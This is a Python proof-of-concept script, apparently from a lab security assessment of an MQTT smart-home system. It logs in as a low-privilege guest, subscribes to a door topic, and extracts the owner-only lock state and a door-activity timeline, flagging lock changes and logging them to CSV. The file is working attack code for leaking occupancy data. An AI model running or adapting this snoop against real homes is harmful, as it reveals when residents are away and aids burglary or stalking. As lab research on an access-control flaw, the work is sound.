#!/usr/bin/env python3
"""passive_snoop.py — LAB USE ONLY. attack2 (confidentiality), PASSIVE vector.

Finding: the household-guest role is granted subscribe on smarthome/door/info so
it can "see the door's state" (open/closed). But the door firmware publishes its
FULL state in that payload, including the lock field (firmware/esp32-clients/
src/devices/door.cpp, getInfo()):

    {"event":"state_commanded","state":"CLOSED_LOCKED","door":"CLOSED",
     "lock":"LOCKED","led_ready":true}

Lock state is owner-only: guest cannot lock/unlock and was not meant to know it
(scripts/dynsec-bootstrap.sh). Topic-level ACLs cannot filter payload fields, so
a guest that merely LISTENS to door/info already learns:
  - the confidential LOCK state of the home, and
  - a behavioural / occupancy timeline (every open/close/lock/unlock, with times),
which together reveal when the home is locked up or active/empty.

This script connects as guest, subscribes to door/info, reads it (unlike the
availability slow-reader, confidentiality requires actually reading), and
extracts the leaked fields.

Attacker model: authenticated guest, on-LAN, no TLS break, not admin — see
scripts/confidentiality/MODEL.md. Password: $MQTT_GUEST_PASSWORD or prompted; never stored.
"""

import getpass
import json
import os
import ssl
import sys
import threading
import time
from datetime import datetime

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP   = "192.168.0.16"
HOSTNAME    = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT        = 8883
USER        = "guest"
CA_FILE     = os.path.expanduser("~/mqtt-ca/ca.crt")

SUB_TOPIC   = "smarthome/door/info"   # guest: subscribe allowed
QOS         = 1
LOGFILE     = os.environ.get("SNOOP_LOG")   # optional CSV path; None = stderr only


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1: CONNACK + SUBACK) ─────────────────
def preflight(password, sub_topic):
    """Confirm auth (CONNACK) and that we are authorized to subscribe to
    sub_topic (SUBACK) before snooping — both are checkable in MQTT 3.1.1."""
    state = {"conn": None, "sub": None}
    ev = {"conn": threading.Event(), "sub": threading.Event()}

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        ev["conn"].set()

    def on_subscribe(client, userdata, mid, reason_codes, properties):
        state["sub"] = reason_codes[0]
        ev["sub"].set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    c.on_subscribe = on_subscribe
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not ev["conn"].wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)
        c.subscribe(sub_topic, qos=QOS)
        if not ev["sub"].wait(10):
            print(f"[preflight] no SUBACK for {sub_topic}", file=sys.stderr, flush=True)
            return False
        if state["sub"].is_failure:
            print(f"[preflight] NOT authorized to subscribe {sub_topic}: "
                  f"{state['sub']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] subscribe {sub_topic} authorized ({state['sub']}).",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── SNOOP ─────────────────────────────────────────────────────────────────
seen = {"count": 0, "lock": None, "door": None, "log": None}


def _log_csv(ts_iso, event, door, lock, state, led_ready):
    if seen["log"] is None:
        return
    seen["log"].write(f"{ts_iso},{event},{door},{lock},{state},{led_ready}\n")
    seen["log"].flush()


def on_message(client, userdata, msg):
    now = datetime.now()
    ts = now.strftime("%H:%M:%S")
    raw = msg.payload.decode("utf-8", "replace")
    try:
        d = json.loads(raw)
    except Exception:
        d = None
    if not isinstance(d, dict):
        print(f"{ts}  (non-JSON) {raw!r}", file=sys.stderr, flush=True)
        return

    event = str(d.get("event", "?"))
    door = str(d.get("door", "?"))
    lock = str(d.get("lock", "?"))
    state = str(d.get("state", "?"))
    led_ready = d.get("led_ready")
    led_ready = "" if led_ready is None else str(led_ready).lower()
    seen["count"] += 1

    note = ""
    if event == "connected":
        # The door re-publishes full state (incl. lock) on every (re)connect:
        # an unprompted lock snapshot + a device power/network-outage signal.
        note = "   <-- DEVICE (RE)CONNECT: unprompted full-state leak"
    if lock not in ("?", "None") and lock != seen["lock"]:
        if seen["lock"] is not None and not note:
            note = f"   <-- LOCK changed {seen['lock']} -> {lock}"
        seen["lock"] = lock
    if door not in ("?", "None") and door != seen["door"]:
        seen["door"] = door

    print(f"{ts}  event={event:<16} door={door:<7} [LEAK] lock={lock:<9} "
          f"state={state}{note}", file=sys.stderr, flush=True)
    _log_csv(now.isoformat(timespec="seconds"), event, door, lock, state, led_ready)


# ── MAIN ────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    password = get_password()

    print("=" * 56, file=sys.stderr, flush=True)
    print(f" attack2/confidentiality — PASSIVE door/info snoop", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP} (as {HOSTNAME}), topic {SUB_TOPIC}", file=sys.stderr, flush=True)
    print(" Leaking: lock state (owner-only) + door-activity timeline", file=sys.stderr, flush=True)
    print("=" * 56, file=sys.stderr, flush=True)

    if not preflight(password, SUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials / ACLs.", file=sys.stderr, flush=True)
        sys.exit(1)

    if LOGFILE:
        seen["log"] = open(LOGFILE, "a", encoding="utf-8")
        if seen["log"].tell() == 0:
            seen["log"].write("iso,event,door,lock,state,led_ready\n")
        print(f"[info] logging to {LOGFILE}", file=sys.stderr, flush=True)

    c = make_client("", password)
    c.on_message = on_message
    c.connect(HOSTNAME, PORT, keepalive=60)
    c.subscribe(SUB_TOPIC, qos=QOS)
    c.loop_start()
    print("[active] snooping door/info. The door reports only on events; "
          "trigger one (or use lock_state_oracle.py) to see a leak now. Ctrl+C to stop.",
          file=sys.stderr, flush=True)
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(f"\n[!] Stopping. {seen['count']} door/info messages captured; "
              f"last known lock = {seen['lock']}.", file=sys.stderr, flush=True)
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass
        if seen["log"]:
            seen["log"].close()
